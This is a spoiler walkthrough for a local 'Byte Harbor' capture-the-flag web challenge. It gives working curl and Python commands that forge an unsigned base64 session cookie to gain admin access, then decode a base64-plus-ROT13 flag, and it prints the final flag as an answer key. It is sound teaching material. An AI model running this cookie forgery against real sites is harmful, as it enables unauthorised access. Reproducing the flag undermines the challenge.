# SOLUTION.md — Byte Harbor CTF Walkthrough

> **Spoiler warning.** This file contains the full, step-by-step solution and
> the final flag. If you want to solve the challenge yourself first, stop
> reading now and go back to `README.md`.

This walkthrough was produced and verified by actually running the
application (`python3 app.py` with `Flask==3.0.3`, `PORT=5050` in testing)
and solving it with real HTTP requests (`curl`). Every command below was
executed against a live instance and produced the exact output shown.

---

## Overview of the three steps

| Step | Skill practiced | Goal |
|---|---|---|
| 1 | Basic recon | Notice the hint in a response header and an HTML comment |
| 2 | Cookie / session manipulation | Decode, edit, and re-encode the `harbor_session` cookie to become "admin" |
| 3 | Encoding awareness | Pull an obfuscated (base64 + ROT13) flag out of the control room and decode it |

The app never requires guessing or brute force — every step is reachable
by following hints that are deliberately left in the HTTP responses and
page source.

---

## Step 1 — Recon

Visit the home page and inspect the response headers and HTML source.

```bash
curl -s -i -c cookies.txt http://localhost:5000/ -o index.html -D headers.txt
cat headers.txt
```

You'll see a custom response header on **every** response from the app:

```
X-Harbor-Hint: Every voyage starts with a cookie. Check what harbor_session says about you.
```

Looking at `index.html`'s source (`<head>`), there's also an HTML comment
left in by a "sleepy dev":

```html
<!--
  Dev note: the harbor master said the control room login is "whatever
  the harbor_session cookie claims you are." Seems trust-y but not my
  problem. -- reminder left in by a sleepy dev, not meant to ship.
-->
```

Both hints point at the same thing: the `harbor_session` cookie controls
whether you're treated as an admin.

The first request also sets a cookie, visible in `cookies.txt` / the
`Set-Cookie` header:

```
Set-Cookie: harbor_session=eyJpc19hZG1pbiI6IGZhbHNlLCAidXNlciI6ICJndWVzdCJ9; Path=/; SameSite=Lax
```

**Checkpoint:** you've identified that `harbor_session` is a base64 blob and
that it (not a server-side session store) decides your admin status.

---

## Step 2 — Cookie / session manipulation

### 2.1 Decode the cookie

The cookie value is plain base64 — no signature, no encryption:

```bash
python3 -c "
import base64
print(base64.b64decode('eyJpc19hZG1pbiI6IGZhbHNlLCAidXNlciI6ICJndWVzdCJ9').decode())
"
```

Output:

```json
{"is_admin": false, "user": "guest"}
```

It's just a JSON object, base64-encoded. `is_admin` is exactly what it
sounds like.

### 2.2 Edit and re-encode it

Flip `is_admin` to `true` (and optionally change `user`), then
base64-encode the result again:

```bash
python3 -c "
import base64, json
print(base64.b64encode(json.dumps({'is_admin': True, 'user': 'admin'}).encode()).decode())
"
```

Output:

```
eyJpc19hZG1pbiI6IHRydWUsICJ1c2VyIjogImFkbWluIn0=
```

### 2.3 Send the forged cookie and unlock the control room

```bash
curl -s -i -b "harbor_session=eyJpc19hZG1pbiI6IHRydWUsICJ1c2VyIjogImFkbWluIn0=" \
  http://localhost:5000/control-room
```

Result: **HTTP 200**, and the page content is the Harbor Control Room
(instead of the 403 "Harbor Patrol Says No" page you'd get with the
original guest cookie — verified: a request with no cookie at all returns
`HTTP/1.1 403 FORBIDDEN`).

**Checkpoint:** you are now treated as admin, purely because you edited a
client-side cookie the server never verified.

---

## Step 3 — Decode the obfuscated flag

The control room page links to `/static/console.js` and to
`/api/console/status`. Either one leaks the same encoded flag — the app is
built this way on purpose, to show that hiding something in client-side JS
is not the same as protecting it.

### 3.1 Grab the encoded diagnostics

```bash
curl -s -b "harbor_session=eyJpc19hZG1pbiI6IHRydWUsICJ1c2VyIjogImFkbWluIn0=" \
  http://localhost:5000/api/console/status
```

Output:

```json
{
  "diagnostics_b64_rot13": "c3ludHtwMDB4djNmX3l2cl9vaGdfZjNlaTNlZl9mdTBoeXFhZ19nZWg1Z19ndTN6fQ==",
  "note": "diagnostics are rot13'd then base64-encoded before transit",
  "operator": "admin",
  "status": "online"
}
```

(`static/console.js` contains the exact same base64/rot13 string in a
`console.log(...)` line, reachable without even forging the cookie, which
is itself the lesson for Step 3 — see Security Considerations in the
README.)

### 3.2 Decode it: base64-decode, then ROT13

```bash
python3 -c "
import base64, codecs
s = 'c3ludHtwMDB4djNmX3l2cl9vaGdfZjNlaTNlZl9mdTBoeXFhZ19nZWg1Z19ndTN6fQ=='
raw = base64.b64decode(s).decode()
print(codecs.encode(raw, 'rot_13'))
"
```

Output:

```
flag{c00ki3s_lie_but_s3rv3rs_sh0uldnt_tru5t_th3m}
```

---

## Final step — Submit the flag

```bash
curl -s -X POST -H "Content-Type: application/json" \
  -d '{"flag":"flag{c00ki3s_lie_but_s3rv3rs_sh0uldnt_tru5t_th3m}"}' \
  http://localhost:5000/submit
```

Verified response:

```json
{"message":"Correct! You docked the ship. Challenge complete.","success":true}
```

A wrong flag correctly returns HTTP 400 with
`{"success": false, "message": "Not quite - keep exploring the harbor."}`
(also verified live).

---

## The flag

```
flag{c00ki3s_lie_but_s3rv3rs_sh0uldnt_tru5t_th3m}
```

---

## Full verified command sequence (copy/paste)

Assuming the app is running on `http://localhost:5000` (adjust the port if
you changed it):

```bash
BASE=http://localhost:5000

# Step 1: recon
curl -s -i -c cookies.txt "$BASE/" -o index.html -D headers.txt
grep X-Harbor-Hint headers.txt
grep -A3 "Dev note" index.html

# Step 2: forge the admin cookie
NEWCOOKIE=$(python3 -c "
import base64, json
print(base64.b64encode(json.dumps({'is_admin': True, 'user': 'admin'}).encode()).decode())
")
curl -s -i -b "harbor_session=$NEWCOOKIE" "$BASE/control-room"

# Step 3: pull and decode the flag
curl -s -b "harbor_session=$NEWCOOKIE" "$BASE/api/console/status"
FLAG=$(python3 -c "
import base64, codecs
s = 'c3ludHtwMDB4djNmX3l2cl9vaGdfZjNlaTNlZl9mdTBoeXFhZ19nZWg1Z19ndTN6fQ=='
raw = base64.b64decode(s).decode()
print(codecs.encode(raw, 'rot_13'))
")
echo "$FLAG"

# Submit
curl -s -X POST -H "Content-Type: application/json" \
  -d "{\"flag\":\"$FLAG\"}" "$BASE/submit"
```

This whole sequence was run against a live instance of the app during the
writing of this document and returned
`{"success": true, "message": "Correct! You docked the ship. Challenge complete."}`.
